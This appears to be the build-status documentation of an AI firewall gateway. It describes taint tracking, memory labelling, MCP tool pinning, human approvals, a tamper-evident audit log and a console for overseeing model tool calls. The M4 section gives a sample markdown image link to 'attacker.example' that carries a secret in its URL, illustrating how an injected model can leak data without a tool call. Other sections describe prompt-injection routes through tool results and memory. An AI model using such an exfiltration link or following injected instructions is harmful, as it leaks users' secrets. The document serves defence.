# Milestones and build status

What is built, what is only partly built, and what is not built, milestone by milestone, together with
the detailed behaviour of each feature. For what the product is and how to run it, see the
[README](../README.md); for the plan behind the milestones, see
[`implementation-plan.md`](implementation-plan.md); for the reasoning, [`design.md`](design.md).

## Status

M0 (scaffold, schema), the core of M1 (canonical events, OpenAI-compatible AI gateway), M2
(Cedar policy engine, decision wrapper, tool registry), the code of M3 (detection) and the
single-node core of M4 (session taint, flow rules, budgets), the core of M5 (the MCP gateway), M6 (durable approvals), the core of M7 (tamper-evident audit log, policy replay, metrics, event export) and M8 (the web console) are built.
**Deny by default**: a tenant with no active policy bundle gets no model access and no tool calls.
For M3, a small published prompt-injection model is packaged and measured ([`cpu-classifier.md`](cpu-classifier.md));
no model of our own has been trained, and the packaged one has not been calibrated on real traffic (see
`models/README.md`). For M4, session ownership
across several gateway nodes is not built (state is shared through Postgres). For M5, upstream servers are Streamable HTTP only (no
stdio), and resources and prompts are not proxied (see the MCP section for the full list). For M6,
the agent repeats a held call after approval (the gateway does not run stored calls for it), and
the console inbox decides through the same API (see the Approvals section below for the full list). For M7, OpenTelemetry covers traces, not metrics; Alertmanager rules and a Grafana dashboard ship in
`deploy/`, `fw alert` rules post to Slack, webhooks or email through the approval notifiers, checkpoints live in the same database as the log, and the key
is rotated with `fw keys rotate` (see the audit section for the full list). For M8, OIDC sign-in is
built alongside API-key sign-in, health shows the serving gateway's own counters (not Prometheus),
and the console's writes use the gateway's database role (see the console
section for the full list). M9 (evaluation, hardening, rollout) is **partly** done: the harness, the
adversarial and fuzz tests, the threat-model fixes, the load test and the backup drill are built and
run, but only on **synthetic** scenarios and a 2-core container; no public suite has been run with a real
model, there are no reference-hardware numbers, and no design partner has been onboarded (see the M9
section below for the full list).

M10-M15 are **partly** built: the router with trust classes and health probes (M10), outbound
send-to-model decisions with redaction and fingerprints (M11), the first-pass CONNECT proxy with
per-provider `credential_mode` (M12), policy authoring (M13), the metrics panel (M14) and export
sinks (M15). M16 (usage and cost attribution), M17 (content filter packs, see
[`content-filter-packs.md`](content-filter-packs.md)), M18 (the manual kill switch, see
[`kill-switch.md`](kill-switch.md)) and M19 (the defiance guard, see
[`defiance-guard.md`](defiance-guard.md)) are built. The plan and the sections below list what is still
missing for each.


## Sessions, taint and budgets (M4)

Facts that decide a call outlive the request. Per session, Postgres keeps taint, data classes, the
highest injection / exfiltration / toxicity / PII scores, the targets (addresses, hosts, paths) the
user has mentioned, a window of recent events and the remaining budget.

- **Taint.** Anything a tool returned is `untrusted` for the rest of the session. Policy decides what
  that means; the baseline holds writes, irreversible calls and spending while a session is tainted,
  and a high injection score blocks tool calls outright. Taint only grows.
- **Where untrusted content came from.** A tool result also adds `untrusted:<source>`: `web`, `file`,
  `memory`, `child_agent` or `tool`. A tool declares its source in the registry (`source: web`), or it
  is derived: a memory read is `memory`, a URL facet `web`, a path facet `file`, anything else `tool`.
  Policies can tell a web page from a file: `context.taint.contains("untrusted:web")`.
- **Memory.** An agent's long-term memory is a way for a tainted session to reach a clean one. A
  tool can declare the store it reads or writes:
  `memory: {store: team-notes, access: read|write|read_write, scope: tenant|principal, recall: tool_result|prompt}`.
  - **Writing.** An allowed write carries the writing session's taint, data classes and scores into the
    store before the write is released. If that cannot be saved, the call is refused
    (`session_state_unavailable`).
  - **Reading back through a tool.** A session that reads the store back through a tool inherits all of
    it, plus `untrusted:memory`. If the store's labels cannot be read, the result counts as lost session
    state: the chat request is refused (so the agent's retry reads it again), and over MCP the result is
    withheld. A secret written in one session makes a send from another session that
    recalled it a `forbid-secret-to-sink`, even when the recalled text shows no secret.
  - **Recall in the prompt** (`recall: prompt`, Hermes Agent's MEMORY.md and USER.md, registered in
    `deploy/registry/agent-builtins.yaml`): the store's contents come back in the system prompt of
    every later session, where the gateway cannot tell them from the operator's. So every session of
    whoever shares the store (one person, `scope: principal`; or the tenant) starts with its labels.
  - **Clearing.** Labels only grow. A person clears a store with
    `fw memory declassify --tenant T --store S [--principal P] --by you --reason "..."` (taint and
    injection/exfiltration scores; data classes stay). The command is recorded on the audit chain and
    in `memory_declassifications`. `fw memory list` shows what each store carries.
  - **Unmatched results.** A result is matched to its call through the session's recent-event window (20
    events). A result that cannot be matched (a call ID the gateway never saw or that has left the window,
    a tool the bundle no longer has) carries the labels of every store a tool can read, since it may have
    come from any of them.
  - **Limits.** Memory the agent keeps in ordinary files it loads into its prompt (an `AGENTS.md` written
    with a file tool) is not tracked unless that file tool is declared as memory.
- **Child agents.** Send `X-FW-Parent-Session: <parent id>` with the child's requests. The child
  inherits the parent's taint, data classes, scores and known targets; nothing flows back.
- **Declassification.** `fw session declassify --tenant T --session S --by you --reason "..."` clears that
  session's taint and injection/exfiltration scores. The record is append-only. Data classes stay.
- **Sequence signals** (`context.signals`, forbid policies only): `new_target`, `secret_then_sink`,
  `pii_then_sink`, `probing` (three denied calls in the recent window). M19 adds `envelope_violation`,
  `defiance_first`, `quarantined`, `unmentioned_target` and `intent_mismatch`.
- **Budgets.** `fw session limits-set --tenant T --session-calls 200 --session-spend 50 --principal-calls 600 --principal-window-secs 60`.
  Charged atomically before the decision and refunded when the message is denied, so concurrent calls
  cannot overspend. New limits apply to new sessions.
- **Links and images in output.** A model that has read an injected instruction can leak data with
  no tool call by writing `![](https://attacker.example/p.png?d=<secret>)`: the client fetches the
  image itself. Every URL in the model's text (the reply and its reasoning, **streamed or not**)
  whose host is not on the tenant's allow-list is replaced with `[link removed]` (images become
  `[image removed]`). A whole response carries `x-fw-links-removed: <count>`; a stream cannot add a
  header once it has started, so the gateway logs the count. **Deny by default: with no allow-list,
  every URL is removed.** Set the hosts with `fw session limits-set --tenant T --link-allow docs.example.com --link-allow '*.cdn.example.com'`
  or in the console (**Filters**, *Links and images*); `--link-allow '*'` switches stripping off.
  Entries are exact hosts or `*.suffix` (subdomains only).
- **What is removed is the tenant's choice** (`--link-mode`, or the console): `all` (links and
  images; the default), `images` or `off`. `images` removes only what a client can fetch by itself:
  markdown images, anything inside an HTML tag or a `<style>` element (HTML `<a href>` links
  included), reference definitions (an image anywhere can use them), encoded URLs, and a markdown
  destination whose label cannot be found or holds a backtick, `<` or `>` (markdown reads code
  spans, autolinks and HTML before brackets, so such a label cannot be trusted to start where it
  seems to). A bare URL, a markdown `[text](url)` and an autolink `<https://...>` stay, whatever
  their host. Chat apps that preview links (Slack, Teams) fetch
  those by themselves too, so use `all` where replies reach such an app. Changes are on the audit
  chain; gateways pick them up within seconds.
- **How URLs are found.** The filter looks for URLs, not markdown syntax, and reads hosts the way
  browsers do (`user@host`, backslashes, percent-encoding, entity-encoded and line-broken URLs,
  `javascript:`/`data:` schemes, `mailto:` by recipient domain). An HTML tag ends at the first `>`
  outside a quoted attribute value, so `alt="a>b"` cannot end it early. It also removes URLs inside
  code blocks, because a filter that parses differently from the client can be walked around. An
  allow-listed host that serves attacker-controlled content is still a channel; list only hosts you
  trust.
- **Streamed text** is held back until nothing in it can still change: it is released up to the
  last word break before any HTML tag, markdown link or reference definition still open, and judged
  exactly as the whole text would be. Prose therefore arrives a word behind, and a link or tag
  arrives whole. A construct left open past 1 KiB is released anyway, with any URL inside an HTML
  tag still open removed whatever its host. When a block of text ends mid-stream (the reply starts
  after the reasoning, a tool call goes out), everything held is sent, and a word cut off there is
  judged together with whatever continues it. Each choice of a request with `n` > 1 is handled on
  its own. While stripping is on, the gateway writes the text chunks itself, keeps the other fields
  of the provider's chunks (the `role`), and drops log probabilities from every chunk it passes on (the finish chunk included), since they spell out
  the text.
- **Lost state means deny.** If Postgres cannot be reached, a session ID belongs to someone else, or
  a charge or save fails, tool calls are denied (`session_state_unavailable`); plain chat follows
  `FW_FAIL_OPEN_TEXT`.

Not built: session ownership and forwarding between gateway nodes, labels per span of text (they are
per message), budgets for write targets and bytes out. See the plan for the full list.

## Defiance guard (M19)

Holds a model to its instructions when nobody is attacking it. In full, with its limits:
[`defiance-guard.md`](defiance-guard.md).

- **Instructions become rules.** What the system prompt, the user and the request's own fields
  (`tool_choice`, offered tools, `response_format`) say about tools, effects, places and the form of the reply is
  read without a model and kept per session, in versions. English only; what reads like a limit but was
  not understood is listed (`fw session instructions`, `fw session show`, the console's session page).
- **A call against one is refused.** The first time the model is told which instruction it goes against and
  asked again; then calls wait for a person; the fourth takes the session's tools away until a person
  releases it (`fw session quarantined`, `fw session release`, or the console).
- **New destinations are held in every session**, not only after untrusted content (`stepup-new-target`).
- **Habits per model** (tools, hosts, call shapes) are learned; something new after 200 ordinary calls is a
  `model_drift` record, a metric and an alert, never a block (`fw model habits`, the console's Detection page).
- **An intent score** can hold calls that do not serve the task. It needs a model with a fourth output and a
  certified threshold; none is packaged.

Not built: a trained intent model, other languages than English, the second try and the intent score for MCP
calls. No real model has been measured.

## MCP gateway (M5)

Agents connect to `POST /mcp` (MCP over Streamable HTTP) with their gateway API key. The gateway
connects to the real MCP servers, holds their credentials, and decides every call and result with the
same pipeline as chat.

- **Register a server** (operator): `fw mcp add --tenant T --name ws --url https://...`, then
  `fw mcp set-credential --tenant T --name ws` (reads the value from standard input or `--value-env`;
  never from an argument), then `fw mcp sync --tenant T --name ws`. Credentials are encrypted in
  Postgres with AES-256-GCM under `FW_MASTER_KEY` (`fw mcp keygen` makes one), bound to the tenant,
  server name and URL, so a copied or redirected row does not decrypt, and `fw mcp add` with a new URL
  removes the credential. The key is not in the database; lose it and the
  credentials must be entered again. The credential is sent to that server only, redirects are not
  followed, and the agent's own key and session header are never forwarded.
- **One merged, namespaced tool list** (`ws.read_file`). A tool is listed only if the **active policy
  bundle** holds it `approved` **with the same pin** the server presents now. The pin is a hash of the
  description, title, input and output schema and annotations (key order does not matter), and the agent
  is served those parts and nothing else the server sends (`_meta`, `icons`). Change any of them upstream
  and the tool disappears from the list and cannot be called, until `fw mcp sync` records the new
  version as `needs_review`, someone approves it, and a bundle built from the registry is activated.
  `fw mcp sync` shows what changed (old and new description, whether the schema changed), keeps the
  effects and facets a person declared, and **blocks** a tool whose description, parameter
  descriptions or schema contain injection or exfiltration instructions. The gateway itself never
  writes the registry.
- **`tools/call`** is checked like a proposed call in chat: arguments parsed from the raw text (a
  repeated key is refused), session budgets charged, detection, Cedar. A refusal or a held step-up
  comes back as a tool result with `isError: true` and the reason, which the model can read; nothing
  reaches the server. A redacting policy rewrites the arguments before they are forwarded.
- **Results** become `ToolResult` events: scanned, recorded, and the session is marked `untrusted`
  (and keeps any injection score) **before** the model sees them; if that cannot be saved the result is
  withheld. Results carry `_meta: {"ai-firewall/untrusted": true, "ai-firewall/origin": "<server>"}`.
  Results are labelled and scanned, **not censored**: a page containing a recognisable injection is
  still delivered, but the session is then refused every tool call (baseline `forbid-injection-suspected`).
- **One session for chat and tools.** Send the same `X-FW-Session` (and `X-FW-Parent-Session`) on the
  chat requests and on `/mcp`; taint from a fetched page is then on record when the model proposes the
  next call. Without it, calls group under the MCP session id, scoped to the caller. A session id that
  belongs to someone else is refused (`session_state_unavailable`).
- **Transport.** JSON replies only; no batching; a browser `Origin` must be listed in
  `FW_MCP_ALLOWED_ORIGINS` (agents send none); `MCP-Protocol-Version` 2025-06-18 and 2025-03-26.
  `GET /mcp` returns 405 (no server-to-client stream).
- **Baseline consequences to know about.** After any tool result, writes are held (`stepup-tainted-write`),
  so an agent that reads a file and then emails it gets a held call; and an email address the user
  typed counts as personal data, so emailing it is held (`pii-then-sink`). Held means not executed
  until a person approves it (see Approvals).

Not built: stdio upstream servers and the older HTTP+SSE transport; resources and prompts (the methods
return "not found"); server-to-client requests (sampling, elicitation, roots) and list-changed
notifications; result redaction beyond blocking; per-principal tool listing (the list is the tenant's;
Cedar still decides each call per principal); one session per MCP connection (sessions are by header);
and, with several gateway nodes, anything beyond what M4 gives (state is shared through Postgres).
An upstream server can still change what a tool *does* without changing what it *says*; the pin covers
what the model and reviewer read.

## Approvals (M6)

A step-up never holds a connection open. The first time a call is held, the gateway stores an
**approval** and tells the agent its ID; a person approves or denies it; the agent then **repeats the
same call** and the gateway lets it through once.

- **Held call.** The agent gets `approval_required` and text naming the approval ID and its expiry
  (a tool error on `/mcp`, a refusal in chat, streaming or not). Repeating the call while it is
  pending returns the same ID; no second request or notice is created.
- **What an approval is bound to:** tenant, session, principal, tool (and its pin), and the hash of the
  canonical arguments. A different argument (amount 1000 instead of 100), another session, another
  tool or another principal needs its own approval. It is **single use**: it moves
  `pending -> approved -> consumed` (or `denied` / `expired`), enforced by a database trigger, and
  consuming is one conditional `UPDATE`, so three concurrent retries release the call exactly once.
  An approval is spent only when the whole message is allowed.
- **On the repeat** the gateway evaluates the call from scratch (schema, Cedar, session state) with
  the approval presented. An approval clears only a step-up: it never grants permission and never
  overrides a `forbid` without `@verdict`. If anything changed (a new injection score, a policy that now
  forbids, the tool's pin) the call is refused and the approval stays unspent.
- **Who may approve** is Cedar: `action == Action::"approve_tool"` on the tool, with the call's own
  arguments as context. Example: `fw_policy::templates::approver_access` (the team may approve this
  tool) and `approver_up_to_amount` (only up to a limit). The control API refuses an approver who is
  the requester, in the code and again in a table constraint. With no approver rule, nobody can
  approve. Someone with no stake in a request gets `404`, not `403`.
- **Control API** (same bearer API keys as the gateway): `GET /v1/approvals?state=pending`,
  `GET /v1/approvals/{id}` (shows tool, exact arguments, why it was held, who asked, `can_decide`),
  `POST /v1/approvals/{id}/approve` and `/deny` with `{"note": "..."}`. You see what you requested and
  what you may decide. A denial stands until the request's original deadline.
- **Expiry.** Default one hour per tenant (`fw session limits-set --approval-ttl-secs`, 30 s to 30 days).
  Past the deadline an approval cannot be decided or used; a sweep (`FW_APPROVAL_SWEEP_SECS`, on every
  node) marks it `expired`, and the repeated call opens a fresh request.
- **Notifications.** `fw notifiers add --kind webhook|slack|email`. The destination is read from an
  environment variable or stdin and stored encrypted under `FW_MASTER_KEY`. The message shows the tool,
  the exact arguments, why it was held, who asked, the expiry and the approval ID. Webhooks are signed
  (`X-FW-Signature: sha256=<HMAC-SHA256 of the body>`, and `X-FW-Signature-V2` over
  `<X-FW-Timestamp>.<body>`, so that a receiver can refuse old ones) and carry `X-FW-Delivery`; Slack is an incoming
  webhook; email goes through `FW_SMTP_URL` / `FW_SMTP_FROM` (use `smtps://`; `smtp://` is unencrypted).
  Notices come from a database outbox written in the same transaction as the approval and are retried
  with back-off (30 s doubling to 15 min, `FW_NOTIFY_MAX_ATTEMPTS` tries) by any node.
  Delivery is at least once.
- **Alert rules.** `fw alert add --tenant acme --name all-denies --verdict deny --cooldown 300
  --notifier ops`. A rule matches a committed decision by verdict and reason code (empty matches
  anything), fires at most once per decision and never more often than its cooldown, and delivers
  through an approver notifier. The message names the rule, the decision, the verdict, the code and
  the reason — never the arguments, because delivery is a message, not a decision, and the
  no-arguments rule applies to everything that leaves the service. Notifications come from an outbox
  written in the same transaction as the decision, with the same claim and retry rules as approvals.
  `fw alert test` sends one message without a decision; `--code fail_closed` is what catches a
  forced fail-closed. Alertmanager rules and a Grafana dashboard are in `deploy/`.
- **Operator CLI:** `fw approvals list|show|approve|deny|expire` (approve and deny are a break-glass,
  recorded as `cli:<name>`, not a Cedar decision), `fw notifiers add|list|remove|enable|disable|test`,
  `fw alert add|list|remove|enable|disable|test`.
- **Schema v2.** Approver authority needs the `approve_tool` action, so the policy schema is now
  version 2. Bundles built earlier (schema v1) keep loading and enforcing exactly as before, but nobody
  can approve under them until a bundle is rebuilt and activated.

Not built: the gateway does not run a stored call for the agent or push the
result to it (the agent repeats the call; there is no waiting or long-poll); no replay of the first
result to a retry after the approval is spent (the retry needs a new approval); an approval is bound to
the session, so a different `X-FW-Session` starts over; approver authority is checked when they decide,
not again when the call is released; notifications are tenant-wide (no routing by tool or team), Slack has no
approve/deny buttons, the webhook signature has no timestamp, and a notice is delivered at least once,
not exactly once; no SSO or MFA for approvers (they are API-key principals), and one human holding two
principals can approve their own request; the MCP held notice is text, not a structured `_meta` field.
The Slack and SMTP deliveries are tested against local stand-ins, not real services; TLS to a mail
relay was not exercised.

## Audit log, replay and observability (M7)

Every decision the gateway makes is a record in `decisions`, chained to the one before it:
`record_hash = SHA-256(prev_hash || canonical record)`, one chain per (tenant, gateway node). Each
node signs its chain heads with Ed25519 every 60 s and stores the signed **checkpoint** (with the
public key) next to the log.

- **What is recorded.** Model access, prompts, model text, tool calls (every call proposed by the
  model or sent to `/mcp`, whatever the verdict), tool results and model output. A record names the
  principal, session, verdict, reason code, rules fired, scores and thresholds, the policy bundle
  and model hashes, the preprocessing version, per-stage latency and, for a held call, the approval
  ID (on the request, on any retry that finds it pending and on the call that finally spends it).
- **Consequential calls are committed before they run.** A call that is allowed or redacted and whose
  tool is not purely `reads` (or any allowed call with `FW_AUDIT_SYNC_ALL=true`) waits for its record
  to be committed. If the commit fails or times out the call is refused with `audit_unavailable`,
  before any approval is spent. Everything else is queued and written in batches; a full queue
  drops the record and counts it (`fw_audit_records_dropped_total`). If a message is refused as a
  whole after its calls were committed, the records are flipped to refused (`message_refused`) and a
  `tool_call_withdrawn` record is appended.
- **`fw audit verify --tenant T [--node N] [--from --to] [--public-key HEX] [--anchor FILE]`** recomputes the chain
  and checks every checkpoint. It reports edited records, a recomputed hash, deleted records (a gap),
  forged records, a bad or unexpected signature, a checkpoint that disagrees with the chain, and a
  tail cut off behind a checkpoint. It exits 1 on any problem, so it can run in cron or CI. Without
  `--public-key` each checkpoint is checked against the key stored beside it, which catches edits but
  not a full re-signing by someone with the database: pin the key (kept somewhere the database operator
  cannot edit) to catch that too. With `--anchor` it also compares each chain with where it ended at the last
  check, which catches a chain cut back to an older checkpoint, or removed.
- **`fw audit keygen`** makes the signing seed (`FW_AUDIT_SIGNING_KEY`, 64 hex characters) and prints
  the public key. Without a key the gateway still chains the log but writes no checkpoints, and
  `verify` says so.
- **`fw replay --tenant T [--from --to --limit N] [--bundle HASH]`** loads the bundle each record was
  decided under (by hash), rebuilds the Cedar request from the inputs stored in the record, runs the
  same decision function and compares. `--bundle` replays under a different bundle instead ("what
  would this traffic have done under the candidate?") and reports the differences without failing.
  Records that cannot be replayed are counted by reason (`no_replay_data`, `not_decided_by_policy`,
  `no_bundle_recorded`, `bundle_not_found`, `replay_data_unreadable`).
- **Metrics.** `FW_METRICS_LISTEN` (for example `127.0.0.1:9091`) starts a separate listener serving
  Prometheus text at `/metrics`; set `FW_METRICS_TOKEN` to require `Authorization: Bearer ...`. Series:
  `fw_http_requests_total`, `fw_decisions_total{kind,tool,verdict,code}`, `fw_stage_duration_seconds`,
  `fw_classifier_score`, `fw_fail_closed_total`, `fw_session_state_errors_total`, the `fw_audit_*`
  family (queue depth, records written, dropped or failed, sync commits and failures, refusals, commit
  and wait time), `fw_export_events_total`, `fw_export_failures_total`, `fw_export_lag_records`,
  `fw_approval_queue_oldest_seconds`, `fw_active_bundle_info`, `fw_active_model_info` and
  `fw_metrics_database_up`. Labels are the registered tool name or `unknown`, never text the model
  chose, and a label set is capped at 2000 series. No tenant or principal identifiers appear.
- **Traces (OpenTelemetry).** With `OTEL_EXPORTER_OTLP_ENDPOINT` set, the gateway and the proxy send
  traces over OTLP/HTTP. Each request is a server span, joined to the caller's trace through
  `traceparent` (or only linked to it with `FW_OTEL_ACCEPT_PARENT=false`). Under it are one
  `fw.decision <kind>` span per audit record and a client span per provider call. Decision spans carry
  the verdict, reason code, rules, tool, hashes, stage latencies and the record's id. Spans never carry
  prompts, model output, tool arguments or results, headers or keys, and trace context is not sent to
  providers. Streamed decisions hang under their request too, which stays open until the stream ends.
  See [`install.md`](install.md#traces-opentelemetry).
- **Event export.** `FW_EXPORT_WEBHOOK_URL` (HTTPS only, unless `FW_EXPORT_ALLOW_HTTP=true`; redirects
  are not followed) receives batches as JSON with `X-FW-Signature: sha256=<HMAC>` (and
  `X-FW-Signature-V2` over `<X-FW-Timestamp>.<body>`) when
  `FW_EXPORT_WEBHOOK_SECRET` is set. `FW_EXPORT_SYSLOG=tcp://host:514` (or `udp://`) sends RFC 5424
  messages. Each sink has a cursor per (tenant, node); a cursor moves only after the sink
  acknowledges (any 2xx for the webhook), so delivery is **at least once** and a receiver should
  de-duplicate on (node, seq). While a sink is down the cursor stays put, the lag metric grows and
  nothing is skipped; a permanent 4xx blocks that sink visibly rather than dropping events. Exported
  records carry no tool arguments, only their hash.

What is **not** built: see the list in the implementation plan under "M7: what was built, and what
was not". In short: OpenTelemetry covers traces, not metrics (metrics are Prometheus; Alertmanager
rules and a Grafana dashboard ship in `deploy/`); checkpoints are in the same database (a superuser who removes the tail *and* its checkpoints
is not detected); key rotation is `fw keys rotate`; syslog has no TLS and no application acknowledgement
(UDP offers no delivery guarantee); and detection is not replayed (scores are stored, text is not).

## Audit shipping and export sinks (M15, partly built)

Each tenant can ship its audit trail to its own destinations, configured from the console (**Exports**)
or the CLI (`fw export`). This is separate from the operator-level `FW_EXPORT_*` exporter above, which
is unchanged.

- **Every change is on the chain.** Besides decisions, console changes and payload reads, the chain now
  holds `admin_action` records for every `fw` command that changes a tenant (bundles, tools, MCP
  servers and credentials, API keys, declassify, limits, notifiers, models, detection patterns,
  approvals, export sinks), written on the CLI's own chain (`cli:<host>`, or `FW_CLI_NODE_ID`) **before**
  the command runs; if the record cannot be committed the command does nothing. The record holds the
  command line with secret flags dropped and URLs cut to scheme and host, and the actor from `FW_ACTOR`
  or the login name (`actor_verified: false`: it is what the shell says). Human approve and deny
  decisions through the API or console are `approval_decided` records, also written first.
- **Classes and filters.** Every record is a `decision`, `mutation`, `access` or `system` event
  (derived from its kind; the chain format is unchanged). A sink takes everything, or a filter by
  class, verdict, event kind and tool: for example a security stream of changes, blocks and holds to a
  SIEM, and everything to a warehouse.
- **Sinks:** syslog (`tcp://`, `tls://` per RFC 5425, `udp://`), OpenSearch/Elasticsearch `_bulk`
  (document id `tenant:node:seq`, so resends overwrite), Kafka (pure-Rust client, TLS and SASL
  PLAIN/SCRAM, key `tenant:session`, headers `fw-tenant`/`fw-node`/`fw-seq`), Splunk HEC, S3-compatible
  object storage (gzip NDJSON at `prefix/dt=…/tenant=…/node=…/<first>-<last>.ndjson.gz`, the landing
  zone for Snowflake, BigQuery, Databricks, Athena or ClickHouse; AWS, or self-hosted with `endpoint`),
  OTLP logs over HTTP (to an OpenTelemetry collector, and from there Datadog, Sentinel, Loki), the signed
  webhook, and files on disk under the operator's `FW_EXPORT_FILE_ROOT` for installs with no network
  destination. Formats: native JSON, OCSF, and CEF (syslog only).
- **Asynchronous and shared.** Export never runs on a request. Every gateway node runs a worker that
  takes a lease on a (tenant, sink, node) cursor in Postgres, sends a batch and moves the cursor only
  after the destination acknowledged. Two nodes never send the same range at once; the CLI's chain and
  a stopped node's tail are shipped by whoever holds the lease. Failures back off per cursor (shared by
  all nodes), and one slow sink never delays another. Delivery is **at least once**: de-duplicate on
  (tenant, node, seq).
- **Credentials** (tokens, passwords, secret keys, HMAC keys) are sealed under `FW_MASTER_KEY`, bound to
  the tenant and sink, never shown again, and dropped when the sink's destination changes. Rotating the
  key does not mean re-entering them: `fw keys rotate --tenant <name>` re-seals every stored credential
  in one transaction, reading the new key from stdin while the current key is in the environment.
- **What is never exported:** tool arguments (only their hash) and prompt text.

```sh
fw export add --tenant demo --name siem --kind syslog --set address=tls://siem.internal:6514 \
    --format cef --classes mutation,access,system
fw export add --tenant demo --name lake --kind s3 --set bucket=audit --set region=us-east-1 \
    --set access_key_id=AKIA... --set endpoint=http://minio.internal:9000
fw export set-secret --tenant demo --name lake          # reads the secret key from stdin
fw export test --tenant demo --name lake               # sends one test event now
fw export list --tenant demo                           # state, lag and last delivery per sink
```

Not built yet (see M15 in the implementation plan): before and after values for CLI changes, records
for the approval expiry sweep, the retention guard on partition detach, checkpoint shipping,
deterministic batch ranges for object storage (a retry after new records arrived can write a second,
overlapping object), connect-time address checks for sinks, Splunk indexer acknowledgement, Parquet,
and a 10-minute outage test.

## Console (M8)

The gateway serves a web console at `/console`: watch decisions live, open any decision or session,
decide held calls, write and activate policy, onboard tools, switch detection models, read health,
and run a tenant in shadow mode before enforcing. It is a single-page app (React + TypeScript,
source in `console/`); the built files are committed under `crates/fw-console/assets/` and embedded
in the gateway binary, so building the gateway needs no Node. After changing the app, run
`console/build.sh` and commit the result.

- **Sign-in and roles.** You sign in with your gateway API key (kept in the browser's session
  storage until you close the tab). What you may do is decided by your tenant's active Cedar bundle,
  through three actions (schema version 3): `console_view` (see everything except tool arguments),
  `console_manage` (change policy, tools, models and the shadow switch; includes viewing) and
  `console_payload` (read tool arguments; separate from the other two). Approving a held call stays
  `approve_tool`. Nobody has any of these until a policy grants it, and the console cannot grant
  itself: install the first grant with `fw bundle` (`fw bundle init` writes placeholders; the
  templates are `console_viewer`, `console_admin` and `console_payload_viewer`). A bundle built
  against an older schema loads and works, and grants nobody console access.
- **Live view.** New decisions arrive over a WebSocket (the audit writer sends a Postgres
  `NOTIFY` after each committed batch; the console reads the new rows and applies your filters).
  The socket signs in with its first message, so keys never appear in URLs. Pausing holds new rows in
  the browser; if the feed may have skipped something, the page says so and offers a refresh. A key
  revoked or a role withdrawn ends the feed at the next batch. One gateway process serves up to 200
  viewers.
- **Drill-down.** One decision shows its verdict, the reason, the rules that fired, detection
  scores and the text of the policies that decided it, taken from the bundle it was decided under
  (not the one active now). A session shows its timeline, where untrusted content entered and where
  taint grew, and its state now.
- **Tool arguments** are kept only as the audit record's replay inputs. Views show their hash; the
  arguments themselves need `console_payload`, an explicit confirmation, and write a `payload_viewed`
  audit record **before** anything is shown. If the record cannot be written, nothing is shown
  (`audit_unavailable`). Prompts and model text are not retained, so they cannot be viewed.
- **Changes are audited first.** Every change made in the console writes a `console_action` record
  (who, what, which bundle or tool) before it happens, and fails with `audit_unavailable` if the
  record cannot be committed. A change that then fails leaves an "attempted" record.
- **Users.** Console admins can create people and service accounts, edit names and team
  memberships, inspect their effective console access, and issue or revoke individual API keys.
  Access comes from the active policy bundle; use the team names referenced by its grants.
  New key secrets are displayed once, stored only as hashes, and never written to the audit log.
  Membership changes and revocations take effect within `FW_AUTH_CACHE_TTL_SECS` (5 seconds by
  default). The console blocks edits that remove your own management permission and refuses to
  revoke the key used by your current session. Revoking all of another account's keys removes its
  key-based access while preserving the identity and its audit history.
- **Policies.** Write grants as Cedar (or insert one from a template), **Check** (validation,
  invariants, and the diff against the active bundle as counterexample requests), save, activate or
  roll back. Activation is the same guarded path as the CLI: it refuses a bundle that does not
  validate, asks for confirmation when the bundle allows more than the active one, and, because
  console access is itself a policy, refuses a bundle that would remove the activator's own
  `console_manage` unless they confirm. The built-in guard rails are always included and are not
  editable here.
- **Tools.** Registry with effects, data classes, description pin, status and change history
  (`tool_history`, migration 0013, records who changed what, including changes made by the CLI).
  New or changed tools start as `needs_review`. A registry change only takes effect when a bundle
  built from it is activated; the list marks tools that differ from the running bundle.
- **Models.** Stored calibrated artifacts, their thresholds and report; switch the active one.
- **Providers and models.** Configure model routes and provider credentials. Choose a team and
  click **Easy create permit** beside a provider or model to save a validated `call_model` grant
  in one click. Model grants match the public model name; provider grants match the primary
  catalog provider, including future models once bundled. Further clicks add to the saved draft.
  Review and activate the bundle in the same panel; normal loosening and lockout guards apply.
  Existing grants and invariants are preserved, and routing and outbound data policy still apply.
- **Health.** Decisions, latency per stage against the 10 ms objective, fail-closed rate, audit
  refusals, approvals waiting, versions in force and the gateway nodes seen in the audit log.
- **Metrics (M14, partly built).** Throughput, decisions by verdict, latency percentiles, the
  firewall's own time before a request reaches the provider beside the provider's time to first
  byte, and per-model, per-tool and per-stage tables, over 15 minutes to 24 hours, with dials against
  the 10 ms objective. Each gateway node writes per-tenant 10-second rollups to `metrics_rollups`
  (best effort, never on the request path) and the console sums every node's rows, so unlike Health
  it covers the whole cluster. Percentiles are estimates from merged histograms; a time no node
  reported is a gap, not zero. Rows are kept two days; there is no downsampling yet.
- **Policy authoring (M13, partly built).** Beside the policy editor: every policy **in plain words**,
  written from the policy itself by code (never a model), with all its conditions; **test a request**
  against the draft and the policy in force side by side, with the rules that decided it; and an
  optional **policy assistant** that drafts Cedar from a request in words using one of your catalog
  models. The assistant is off until an administrator picks the model (the console shows which provider
  and URL your policy text goes to), the user must be allowed to use that model, tool descriptions are
  not sent unless switched on, each use is audited before it is sent, and its answer is only a draft
  that goes through the same checks. The activation check now also covers **who may approve held calls
  and who may use the console**: such a change is listed first ("a user in team ops may change policy
  ... in the console") and activation is refused without `--accept-loosening` or the console's
  confirmation, whether sampling or the solver found it.
- **Shadow mode.** Per tenant (default: enforce). In shadow, a refusal or hold that a **policy**
  made lets the call through and the record says what would have happened (`facts.shadow`); the
  enforced verdict is `allow` and the engine's own outcome stays in `facts.policy`, so replay still
  reproduces it. A call that would have been held creates no approval request. Not shadowed, because
  it is not a policy opinion: no active policy, unknown tool, invalid arguments, a redaction that
  cannot be applied, policy errors, fail-closed outcomes, budgets and session-state refusals, audit
  failures, tool pin or status problems on `/mcp`. **The built-in guard rails are policies too, so
  shadow mode lets through what they would refuse** (secrets to external sinks, injection-suspected
  calls, unreviewed tools, held irreversible actions); the console makes you acknowledge this before
  turning it on. Gateways read the switch through a 5-second cache.

**What is not built.**

- **OIDC / SSO.** OIDC sign-in is built (the provider's subject maps to a console user); the roles
  themselves are Cedar, not the identity provider's groups.
- **Prometheus-backed health.** The health page shows the serving process's own counters (and the
  node list from the audit log). Latency percentiles are upper bounds from histogram buckets, and
  the counters are per process, not summed across gateways.
- **The lockout guard** (since M13) checks both that the activator keeps `console_manage` and that
  the bundle leaves at least one administrator; CLI activation, which has no console-role gate,
  needs `--allow-lockout` to bypass either. (The policy diff covers console and approver
  permissions since M13.)
- **Console writes use the gateway's database role.** The console checks roles in the application;
  the database does not enforce them. A compromised gateway process could already write policy
  before M8; the console does not change that.
